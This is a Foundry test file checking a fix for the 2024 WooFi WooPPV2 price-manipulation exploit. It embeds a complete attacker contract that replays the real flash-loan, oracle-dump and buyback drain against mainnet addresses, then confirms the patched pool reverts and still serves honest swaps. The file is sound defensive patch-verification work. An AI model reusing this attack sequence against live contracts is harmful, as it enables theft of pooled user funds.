// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the WooFi WooPPV2 sPMM exploit (Arbitrum, March 2024).
//
// The fix (patch/fix.diff): WooPPV2 moves the price it posts back to the Wooracle by the
// trade's own slippage term `k * price * amount` instead of twice that term. This is the
// first fix WooFi committed after the incident (woonetwork/WooPoolV2 f5fe28acc7, "Make local
// price adjust in same ratio with swap slippage"). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-03-Woofi_exp --match-path test/Woofi_patch.sol -vv

interface ILBTFlashloanP {
    function flashLoan(address receiver, bytes32 amounts, bytes calldata data) external;
}

interface ISiloP {
    function deposit(address _asset, uint256 _amount, bool _collateralOnly) external returns (uint256, uint256);
    function liquidity(address _asset) external view returns (uint256);
    function borrow(address _asset, uint256 _amount) external returns (uint256, uint256);
    function repay(address _asset, uint256 _amount) external returns (uint256, uint256);
    function withdraw(address _asset, uint256 _amount, bool _collateralOnly) external returns (uint256, uint256);
}

interface IWooPPV2P {
    function swap(
        address fromToken,
        address toToken,
        uint256 fromAmount,
        uint256 minToAmount,
        address to,
        address rebateTo
    ) external returns (uint256 realToAmount);
    function poolSize(address token) external view returns (uint256);
}

interface IWooracleV2P {
    struct State {
        uint128 price;
        uint64 spread;
        uint64 coeff;
        bool woFeasible;
    }

    function state(address base) external view returns (State memory);
}

IERC20 constant WOO = IERC20(0xcAFcD85D8ca7Ad1e1C6F82F651fA15E33AEfD07b);
IERC20 constant USDCe = IERC20(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
IERC20 constant WETH_T = IERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
address constant WOOPP = 0xeFF23B4bE1091b53205E35f3AfCD9C7182bf3062;
address constant SILO = 0x5C2B80214c1961dB06f69DD4128BcfFc6423d44F;
address constant UNIV3POOL = 0xC31E54c7a869B9FcBEcc14363CF510d1c41fa443; // USDCe/WETH
address constant LBT = 0xB87495219C432fc85161e4283DfF131692A528BD; // WOO/WETH LB pair
address constant WOORACLE = 0x73504eaCB100c7576146618DC306c97454CB3620;

/// The DeFiHackLabs attack from test/Woofi_exp.sol (same calls, same amounts), moved into its
/// own contract so it can run against both versions.
contract WoofiAttacker {
    uint256 public woo_lbt_amount;
    uint256 public uni_flash_amount;
    uint128 public wooPriceAfterDump;

    function run() external {
        WOO.approve(WOOPP, type(uint256).max);
        WOO.approve(SILO, type(uint256).max);
        USDCe.approve(WOOPP, type(uint256).max);
        USDCe.approve(SILO, type(uint256).max);

        uni_flash_amount = USDCe.balanceOf(UNIV3POOL) - 10_000_000_000;
        IUniswapV3Flash(UNIV3POOL).flash(address(this), 0, uni_flash_amount, new bytes(1));
    }

    function uniswapV3FlashCallback(uint256, uint256 amount1, bytes calldata) external {
        woo_lbt_amount = WOO.balanceOf(LBT) - 100;
        ILBTFlashloanP(LBT).flashLoan(
            address(this), bytes32(woo_lbt_amount), abi.encodePacked(bytes32(woo_lbt_amount), bytes32(0))
        );
        USDCe.transfer(UNIV3POOL, uni_flash_amount + amount1);
    }

    function LBFlashLoanCallback(
        address,
        IERC20,
        IERC20,
        bytes32,
        bytes32 totalFees,
        bytes calldata
    ) external returns (bytes32) {
        uint256 totalFees_ = uint256(totalFees);
        ISiloP(SILO).deposit(address(USDCe), 7_000_000_000_000, true);
        ISiloP(SILO).borrow(address(WOO), ISiloP(SILO).liquidity(address(WOO)));
        USDCe.transfer(WOOPP, 2_000_000_000_000);
        IWooPPV2P(WOOPP).swap(address(USDCe), address(WETH_T), 2_000_000_000_000, 0, address(this), address(this));
        USDCe.transfer(WOOPP, 100_000_000_000);
        IWooPPV2P(WOOPP).swap(address(USDCe), address(WOO), 100_000_000_000, 0, address(this), address(this));
        uint256 woo_amount_swap = 7_856_868_800_000_000_000_000_000;
        WOO.transfer(WOOPP, woo_amount_swap);
        IWooPPV2P(WOOPP).swap(address(WOO), address(USDCe), woo_amount_swap, 0, address(this), address(this));
        wooPriceAfterDump = IWooracleV2P(WOORACLE).state(address(WOO)).price;
        uint256 usdc_amount_drain = 926_342;
        USDCe.transfer(WOOPP, usdc_amount_drain);
        IWooPPV2P(WOOPP).swap(address(USDCe), address(WOO), usdc_amount_drain, 0, address(this), address(this));
        ISiloP(SILO).repay(address(WOO), type(uint256).max);
        ISiloP(SILO).withdraw(address(USDCe), type(uint256).max, true);
        WOO.transfer(LBT, woo_lbt_amount + totalFees_ + 10_000);
        return keccak256("LBPair.onFlashLoan");
    }

    receive() external payable {}
}

contract WoofiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xeff23b4be1091b53205e35f3afcd9c7182bf3062.hex";
    // Trader Joe LBPair rethrows the failed flash-loan callback as this custom error.
    bytes4 constant LB_CALLBACK_FAILED = bytes4(keccak256("LBPair__FlashLoanCallbackFailed()"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 187_381_784);
        vm.label(WOOPP, "WooPPV2");
        vm.label(WOORACLE, "WooracleV2");
        vm.label(SILO, "Silo");
        vm.label(LBT, "LBT");
        vm.label(UNIV3POOL, "Univ3pool");
    }

    function _applyPatch() internal {
        vm.etch(WOOPP, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (WoofiAttacker attacker) {
        // CREATE2 with a fixed salt: an address with no code or balance in the dumped state.
        attacker = new WoofiAttacker{salt: keccak256("woofi-patch")}();
    }

    /// Control: the unpatched WooPPV2 posts a WOO price of 9 raw and its WOO reserve is bought for dust.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 wooReserveBefore = IWooPPV2P(WOOPP).poolSize(address(WOO));
        WoofiAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 wooReserveAfter = IWooPPV2P(WOOPP).poolSize(address(WOO));
        emit log_named_decimal_uint("vulnerable: WooPPV2 WOO reserve before", wooReserveBefore, 18);
        emit log_named_decimal_uint("vulnerable: WooPPV2 WOO reserve after", wooReserveAfter, 18);
        emit log_named_uint("vulnerable: WOO price posted after the dump (1e8)", attacker.wooPriceAfterDump());
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH_T.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDCe", USDCe.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker WOO", WOO.balanceOf(address(attacker)), 18);
        assertEq(attacker.wooPriceAfterDump(), 9, "WOO price collapses to 9 raw");
        assertGt(WETH_T.balanceOf(address(attacker)), 522 ether, "attacker keeps the pool's WETH");
        assertGt(USDCe.balanceOf(address(attacker)), 140_000e6, "attacker nets USDCe");
        assertLt(wooReserveAfter, wooReserveBefore / 100, "pool WOO reserve bought out for dust");
    }

    /// The patched WooPPV2: the same attack cannot be unwound and reverts; the pool keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 wethBefore = WETH_T.balanceOf(WOOPP);
        uint256 usdcBefore = USDCe.balanceOf(WOOPP);
        uint256 wooBefore = WOO.balanceOf(WOOPP);
        uint256 siloWooBefore = WOO.balanceOf(SILO);
        uint256 wooReserveBefore = IWooPPV2P(WOOPP).poolSize(address(WOO));
        uint128 priceBefore = IWooracleV2P(WOORACLE).state(address(WOO)).price;

        WoofiAttacker attacker = _deployAttacker();
        vm.expectRevert(LB_CALLBACK_FAILED);
        attacker.run();

        emit log_named_decimal_uint("patched: WooPPV2 WETH", WETH_T.balanceOf(WOOPP), 18);
        emit log_named_decimal_uint("patched: WooPPV2 USDCe", USDCe.balanceOf(WOOPP), 6);
        emit log_named_decimal_uint("patched: WooPPV2 WOO", WOO.balanceOf(WOOPP), 18);
        assertEq(WETH_T.balanceOf(WOOPP), wethBefore, "pool WETH intact");
        assertEq(USDCe.balanceOf(WOOPP), usdcBefore, "pool USDCe intact");
        assertEq(WOO.balanceOf(WOOPP), wooBefore, "pool WOO intact");
        assertEq(IWooPPV2P(WOOPP).poolSize(address(WOO)), wooReserveBefore, "pool WOO reserve intact");
        assertEq(WOO.balanceOf(SILO), siloWooBefore, "Silo WOO intact");
        assertEq(IWooracleV2P(WOORACLE).state(address(WOO)).price, priceBefore, "oracle price unchanged");
        assertEq(WETH_T.balanceOf(address(attacker)), 0, "attacker gets no WETH");
    }

    /// Why it reverts: replay the attack steps up to the buyback without the flash-loan unwind.
    /// After the same 7.86M WOO dump the patched pool posts about half the price, not 9 raw,
    /// and the 926,342-wei USDCe buyback returns ~3 WOO instead of the whole WOO reserve.
    function test_patched_dumpNoLongerCollapsesPrice() public {
        _applyPatch();
        // Fund a trader with what the attacker held at that point (flash-loaned in the real attack).
        address trader = makeAddr("trader");
        vm.prank(UNIV3POOL);
        USDCe.transfer(trader, 2_200_000e6);
        uint256 dump = 7_856_868_800_000_000_000_000_000;
        deal(address(WOO), trader, dump);

        vm.startPrank(trader);
        USDCe.transfer(WOOPP, 2_000_000_000_000);
        IWooPPV2P(WOOPP).swap(address(USDCe), address(WETH_T), 2_000_000_000_000, 0, trader, trader);
        USDCe.transfer(WOOPP, 100_000_000_000);
        IWooPPV2P(WOOPP).swap(address(USDCe), address(WOO), 100_000_000_000, 0, trader, trader);
        IWooracleV2P.State memory s = IWooracleV2P(WOORACLE).state(address(WOO));
        WOO.transfer(WOOPP, dump);
        uint256 usdcOut = IWooPPV2P(WOOPP).swap(address(WOO), address(USDCe), dump, 0, trader, trader);
        uint128 priceAfter = IWooracleV2P(WOORACLE).state(address(WOO)).price;
        USDCe.transfer(WOOPP, 926_342);
        uint256 wooOut = IWooPPV2P(WOOPP).swap(address(USDCe), address(WOO), 926_342, 0, trader, trader);
        vm.stopPrank();

        // gamma = k * price * amount (1e18 = 100%): the trade's own slippage term.
        uint256 gamma = (uint256(s.coeff) * s.price * dump) / 1e8 / 1e18;
        emit log_named_uint("patched: WOO price before the dump (1e8)", s.price);
        emit log_named_uint("patched: WOO price after the dump (1e8)", priceAfter);
        emit log_named_decimal_uint("patched: slippage term gamma", gamma, 18);
        emit log_named_decimal_uint("patched: USDCe paid for the dump", usdcOut, 6);
        emit log_named_decimal_uint("patched: WOO bought back for 0.926342 USDCe", wooOut, 18);
        assertEq(priceAfter, ((1e18 - gamma) * s.price) / 1e18, "price moves by exactly the slippage term");
        assertGt(priceAfter, s.price / 3, "price stays within the trade's slippage, not ~0");
        assertLt(wooOut, 10e18, "dust buys only dust");
    }

    /// The patched pool still serves honest traders: a small WOO round trip costs only the spread/fee,
    /// and each swap moves the posted price by exactly its own slippage term.
    function test_patched_roundTripSwapStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.prank(UNIV3POOL);
        USDCe.transfer(alice, 1_000e6);

        vm.startPrank(alice);
        IWooracleV2P.State memory s0 = IWooracleV2P(WOORACLE).state(address(WOO));
        USDCe.transfer(WOOPP, 1_000e6);
        uint256 wooOut = IWooPPV2P(WOOPP).swap(address(USDCe), address(WOO), 1_000e6, 0, alice, alice);
        IWooracleV2P.State memory s1 = IWooracleV2P(WOORACLE).state(address(WOO));
        WOO.transfer(WOOPP, wooOut);
        uint256 usdcBack = IWooPPV2P(WOOPP).swap(address(WOO), address(USDCe), wooOut, 0, alice, alice);
        IWooracleV2P.State memory s2 = IWooracleV2P(WOORACLE).state(address(WOO));
        vm.stopPrank();

        emit log_named_decimal_uint("patched: WOO for 1,000 USDCe", wooOut, 18);
        emit log_named_decimal_uint("patched: USDCe back for that WOO", usdcBack, 6);
        emit log_named_uint("patched: WOO price start / after buy / after sell (1e8)", s0.price);
        emit log_named_uint("  after buy", s1.price);
        emit log_named_uint("  after sell", s2.price);

        // ~1,000 / 0.566 WOO, less spread and fee
        assertGt(wooOut, 1_700e18, "fair amount of WOO");
        assertLt(wooOut, 1_770e18, "no more than the oracle price allows");
        assertLt(usdcBack, 1_000e6, "a round trip never profits");
        assertGt(usdcBack, 980e6, "a round trip costs only spread and fee");
        assertGt(s1.price, s0.price, "buying raises the price");
        assertLt(s2.price, s1.price, "selling lowers the price");
        uint256 gammaSell = (uint256(s1.coeff) * s1.price * wooOut) / 1e8 / 1e18;
        assertEq(s2.price, ((1e18 - gammaSell) * s1.price) / 1e18, "sell moves the price by k*price*amount");
    }
}
